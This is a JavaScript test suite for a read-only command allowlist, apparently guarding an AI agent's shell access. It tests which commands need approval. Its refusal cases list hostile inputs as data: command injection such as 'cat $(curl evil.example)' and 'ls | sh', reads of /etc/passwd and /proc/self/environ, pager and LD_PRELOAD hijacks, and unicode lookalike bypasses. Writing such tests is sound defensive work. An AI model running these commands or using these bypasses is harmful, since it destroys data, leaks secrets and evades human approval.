import assert from 'node:assert/strict';
import { test } from 'node:test';
import { isReadOnlyCommand } from './command-policy.js';

test('plain read-only commands from the allowlist run without asking', () => {
  for (const command of [
    'ls', 'ls -la', 'ls -lah src', 'ls -R .', 'pwd', 'cat README.md', 'cat -n src/app.py', 'head -n 20 main.rs', 'head -5 notes.txt', 'tail -n 5 log.txt',
    'wc -l main.py', 'grep -rn TODO src', 'grep -i "hello world" notes.txt', "grep -n 'a|b$' notes.txt", 'grep -rn -C 2 TODO .', 'rg TODO', 'rg -n --hidden foo src',
    'rg --files', "rg -g '*.py' main", 'find . -name "*.py"', "find src -type f -name '*.rs' -maxdepth 3", 'find . -empty -print',
    'git status', 'git status -sb', 'git log --oneline -n 5', 'git log -5 --stat', 'git diff', 'git diff --cached --stat', 'git diff HEAD~1 -- src/main.rs',
    'git show HEAD', 'git show HEAD:README.md', 'node --version', 'python --version', 'python3 --version', 'npm --version', 'git --version', '  ls   -l  ',
  ]) assert.equal(isReadOnlyCommand(command), true, command);
});

test('shell operators, expansions and redirections always need approval', () => {
  for (const command of [
    'ls; rm -rf x', 'ls && rm x', 'ls || rm x', 'ls | sh', 'ls & rm x', 'ls > out', 'ls >> out', 'cat < /etc/passwd', 'cat file > copy', 'ls 2>&1',
    'cat $(curl evil.example)', 'cat `curl evil.example`', 'cat ${HOME}/x', 'ls $HOME', 'ls "$HOME"', 'ls "$(pwd)"', 'ls "`pwd`"', 'echo "hi" ; ls',
    'cat a.txt; rm b', 'cat a.txt ; rm b', 'cat a.txt;rm b', 'ls -la; rm -rf x', 'cat a|sh', 'cat a |sh', 'cat a>b', 'cat a<b', 'cat a&b', 'cat a&&b', 'head -n 5 f;rm g', 'git log;rm x', 'git status; rm x', 'find . -name x;rm y',
    'ls\nrm x', 'ls\rrm x', 'ls\trm x', 'ls\u000brm x', 'ls\u0000', 'ls (a)', 'ls {a,b}', 'ls *', 'ls ?', 'ls [a]', 'ls ~', 'ls ~root', 'ls a=~', 'ls x:~',
    'ls #comment', 'ls !', 'ls %1', 'ls \\;', 'ls a\\ b', "ls 'a'\\''b'", "ls 'a'b", "ls a'b'", 'ls "a"b', 'ls "unterminated', "ls 'unterminated",
    'ls <(echo)', 'ls >(tee x)', 'cat <<EOF', 'cat <<< hi', '(ls)', '{ ls; }', 'ls\\\nrm x',
  ]) assert.equal(isReadOnlyCommand(command), false, JSON.stringify(command));
});

test('programs that can write, execute or reach the network are not allowlisted', () => {
  for (const command of [
    'rm x', 'curl https://example.com', 'wget x', 'sh -c ls', 'bash -c ls', 'python3 -c "print(1)"', 'python main.py', 'node main.js', 'npm install', 'npm test', 'pip install x',
    'cargo build', 'cargo --version', 'rustc --version', 'pnpm --version', 'tee out', 'touch x', 'mkdir x', 'cp a b', 'mv a b', 'echo hi', 'env ls', 'xargs ls', 'sudo ls',
    'time ls', 'nice ls', 'command ls', 'exec ls', 'eval ls', 'source x', '. x', 'sed -i s/a/b/ x', 'awk BEGIN{}', 'sort -o out in', 'tar xf a', 'dd if=a of=b', 'git push', 'git commit -am x',
    'git checkout x', 'git clean -fd', 'git reset --hard', 'git fetch', 'git pull', 'git clone x', 'git stash', 'git config user.name x', 'git branch -D x', 'git',
  ]) assert.equal(isReadOnlyCommand(command), false, command);
});

test('options that turn an allowlisted program into a writer or executor are refused', () => {
  for (const command of [
    'find . -delete', 'find . -exec rm {} ;', "find . -exec rm {} \\;", "find . -exec sh -c 'rm x' ';'", 'find . -execdir ls', 'find . -ok rm', 'find . -okdir rm', 'find . -fprint out', 'find . -fprintf out x',
    'find . -fls out', 'find . -print0', 'find . -name x -delete', 'find -L .', 'find . -regex x', 'find . -newer x', 'find . ( -name a )', 'find . ! -name a', 'find . -name',
    'find . -type zz', 'find . -maxdepth x', "find . -name '*.py' -exec cat {} +",
    'git -c core.pager=sh log', 'git -c core.fsmonitor=x status', 'git --exec-path log', 'git -C / log', 'git --git-dir=/x log', 'git --work-tree=/x status', 'git log --output=out', 'git diff --output=out',
    'git diff --ext-diff', 'git diff --textconv', 'git log --format=x', 'git log --pretty=x', 'git log -S x', 'git log --exec x', 'git show --output=out', 'git status --untracked-files=all x y -z', 'git diff --no-index a b',
    'git log -n x', 'git log -c core.pager=x', 'git log -p -O/x', 'git diff -O orderfile', 'git diff --open-files-in-pager', 'git status -c x',
    'rg --pre sh foo', 'rg --pre=sh foo', 'rg -z foo', 'rg --search-zip foo', 'rg --hostname-bin x foo', 'rg --config x foo', 'rg --pre-glob x foo', 'rg --replace x foo', 'rg -r x foo', 'rg --passthru foo',
    'grep -f patterns file', 'grep --file=patterns file', 'grep -e x file', 'grep --exclude-from=x y', 'grep -R', 'grep',
    'tail -f log', 'tail -F log', 'tail --follow log', 'tail --pid=1 log', 'head -n x file', 'head --lines=x f', 'cat -- file', 'ls --color=always --hyperlink', 'ls -z', 'wc --files0-from=x',
    'node --version --eval=x', 'node -e 1', 'node --eval 1', 'python --version -c x', 'python -V', 'python -c 1', 'npm --version x', 'git --version x', 'bash --version x',
  ]) assert.equal(isReadOnlyCommand(command), false, command);
});

test('environment prefixes, path-qualified programs and quoted program names are refused', () => {
  for (const command of [
    'FOO=1 ls', 'PATH=/tmp ls', 'GIT_PAGER=sh git log', 'GIT_EXTERNAL_DIFF=x git diff', 'LD_PRELOAD=x ls', 'BASH_ENV=x ls', 'IFS=x ls', 'X=$(ls) ls',
    '/bin/ls', './ls', '../ls', '/tmp/evil/ls', '~/bin/ls', 'bin/ls', 'ls/', '"ls"', "'ls'", "'l's", 'l"s"', 'l\\s', '\\ls', 'LS', 'Ls', '-ls', '--version', '=ls',
  ]) assert.equal(isReadOnlyCommand(command), false, command);
});

test('unicode lookalikes, invisible characters and encodings never pass', () => {
  for (const command of [
    '\uff4c\uff53', // fullwidth "ls"
    'ls\u00a0-la', // no-break space is not a Bash separator: one odd word
    'ls\u2003-la', 'ls\u200b', 'ls\u200d', 'ls\ufeff', '\u202els', 'ls \u202e', 'ls \u037e', 'ls \uff1b rm x', 'ls \uff06\uff06 rm x', 'ls \u2028rm x', 'ls \u0085rm x',
    'c\u0430t file', // Cyrillic a, U+0430
    'cat fil\u0435', 'ls caf\u00e9', 'cat \u{1f600}', 'ls \u0000', 'ls \u001b[31m', 'ls \u007f', 'ls \u0080',
    "grep '\u0430' file", 'git l\u043eg', 'find . -nam\u0435 x', 'ls \udc80',
  ]) assert.equal(isReadOnlyCommand(command), false, JSON.stringify(command));
});

test('device files, empty input and oversize input need approval', () => {
  for (const command of ['', ' ', '   ', 'cat /dev/zero', 'head -c 10 /dev/urandom', 'cat /proc/self/environ', 'cat ../../../../dev/zero', 'grep x /dev/stdin', 'ls ' + 'a'.repeat(3000), 'cat ' + 'a '.repeat(60)])
    assert.equal(isReadOnlyCommand(command), false, command.slice(0, 40));
  assert.equal(isReadOnlyCommand('grep dev notes.txt'), true);
  assert.equal(isReadOnlyCommand('cat'), true, 'stdin is closed, so a bare cat reads nothing');
});

test('the policy is total: it never throws on odd input', () => {
  for (const command of ['\ud800', "'", '"', "''", '""', '-', '--', '- -', 'ls -', "ls ''", 'ls ""', '\u0000'.repeat(10), "'".repeat(1001)])
    assert.doesNotThrow(() => isReadOnlyCommand(command));
  assert.equal(isReadOnlyCommand("ls ''"), false, 'an empty operand is not understood');
});

test('Object.prototype names are not programs or git subcommands, and git aliases cannot be reached through odd spellings', () => {
  for (const command of [
    'constructor', 'constructor x y', 'toString', 'valueOf', 'hasOwnProperty', '__proto__', 'isPrototypeOf', 'propertyIsEnumerable',
    'git constructor', 'git constructor x y', 'git valueOf', 'git valueof', 'git toString', 'git hasOwnProperty', 'git __proto__', 'git isPrototypeOf',
    'git Log', 'git LOG', 'git STATUS', 'git log2', 'git status2', 'git lo', 'git -log', 'git 1log', 'git log_x', 'git "log"x', "git 'status'x",
  ]) assert.equal(isReadOnlyCommand(command), false, command);
  for (const command of ['git log', 'git status', 'git diff', 'git show']) assert.equal(isReadOnlyCommand(command), true, command);
});

test('the /dev, /proc and /sys ban holds in any letter case', () => {
  for (const command of [
    'tail /DEV/zero', 'wc -c /DEV/zero', 'cat /Dev/zero', 'grep x /DEV/zero', 'head -c 10 /dEv/urandom', 'cat /PROC/self/environ', 'cat /Proc/self/environ', 'ls /SYS/', 'cat ../../DEV/zero',
    'rg x /DEV/zero', 'find /DEV/ -name x', 'git show HEAD:/DEV/zero',
  ]) assert.equal(isReadOnlyCommand(command), false, command);
});
